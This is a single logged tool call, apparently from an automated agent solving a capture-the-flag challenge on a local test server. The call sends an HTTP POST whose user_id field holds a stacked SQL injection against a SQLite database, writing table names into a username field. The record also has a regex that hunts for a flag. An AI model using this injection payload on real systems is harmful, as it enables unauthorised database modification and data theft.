# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 将sqlite_master表名写入username字段以便登录后读取","directly_call_identifier":"write_schema_to_username","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"method\": \"POST\", \"url\": \"http://127.0.0.1:32804/password/test\", \"post-params\": \"username=test\u0026user_id=10032' OR '1'='1'; UPDATE users SET username=(SELECT group_concat(name) FROM sqlite_master WHERE type='table') WHERE user_id=10032--\u0026password=hacked2\", \"redirect-times\": 0, \"regexp-match\": \"(flag\\\\{|error|SQL|syntax|dashboard)\", \"show-request\": \"yes\", \"timeout\": 10}","next_movements":[{"id":"write_and_read_flag","op":"doing"}]}
```

